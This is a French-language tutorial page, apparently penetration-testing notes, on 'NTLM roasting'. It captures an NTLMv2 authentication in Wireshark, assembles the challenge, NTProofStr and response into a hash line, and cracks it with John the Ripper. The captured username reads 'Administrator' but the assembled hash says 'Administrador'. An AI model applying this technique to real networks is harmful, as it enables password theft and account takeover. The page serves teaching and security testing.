---
icon: ticket
---

# NTLM Roasting

Depuis une machine Windows, nous provoquons d’abord une authentification NTLM.

{% code overflow="wrap" %}
```bash
dir \\172.16.0.10\c$
```
{% endcode %}

Si nous capturons le trafic dans Wireshark, nous pouvons filtrer sur `NTLMSSP`.

<figure><img src="../../.gitbook/assets/image (22).png" alt=""><figcaption></figcaption></figure>

Nous récupérons alors le challenge envoyé par le serveur.

* 9dcfb27e14194959

<figure><img src="../../.gitbook/assets/image (23).png" alt="" width="563"><figcaption></figcaption></figure>

Dans la réponse, nous retrouvons aussi la partie chiffrée envoyée par le client.

{% code overflow="wrap" %}
```bash
d4742b082e949c7f93311599134ffb9b01010000000000003f0436849deedc01edafeed4fed853a40000000002000c00570048004f0041004d00490001000800570053003000310004001800770068006f0061006d0069002e006c006f00630061006c000300220057005300300031002e00770068006f0061006d0069002e006c006f00630061006c0005001800770068006f0061006d0069002e006c006f00630061006c00070008003f0436849deedc01060004000200000008003000300000000000000000000000003000001f5623fb61aa544eba771039f9b114ac522709c92b06619a67ba812f95c72ee30a001000000000000000000000000000000000000900200063006900660073002f003100370032002e00310036002e0030002e00310030000000000000000000
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (24).png" alt=""><figcaption></figcaption></figure>

Nous relevons également le `NTProofStr`.

* d4742b082e949c7f93311599134ffb9b

<figure><img src="../../.gitbook/assets/image (26).png" alt=""><figcaption></figcaption></figure>

Enfin, il faut identifier le nom d’utilisateur qui effectue la requête.

* Administrator

<figure><img src="../../.gitbook/assets/image (25).png" alt=""><figcaption></figcaption></figure>

Toutes ces valeurs sont ensuite assemblées dans le format attendu par l’outil de cassage.

{% code overflow="wrap" %}
```bash
UserName::Domain:NTLM_Server_Challenge:NTProofStr:NTLMv2Response-NTProofStr
```
{% endcode %}

{% code overflow="wrap" %}
```bash
Administrador::WHOAMI:9dcfb27e14194959:d4742b082e949c7f93311599134ffb9b:01010000000000003f0436849deedc01edafeed4fed853a40000000002000c00570048004f0041004d00490001000800570053003000310004001800770068006f0061006d0069002e006c006f00630061006c000300220057005300300031002e00770068006f0061006d0069002e006c006f00630061006c0005001800770068006f0061006d0069002e006c006f00630061006c00070008003f0436849deedc01060004000200000008003000300000000000000000000000003000001f5623fb61aa544eba771039f9b114ac522709c92b06619a67ba812f95c72ee30a001000000000000000000000000000000000000900200063006900660073002f003100370032002e00310036002e0030002e00310030000000000000000000
```
{% endcode %}

Depuis Linux, nous pouvons alors tenter de casser la réponse NTLMv2.

{% code overflow="wrap" %}
```bash
john admin.ntlmv2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3313).png" alt=""><figcaption></figcaption></figure>
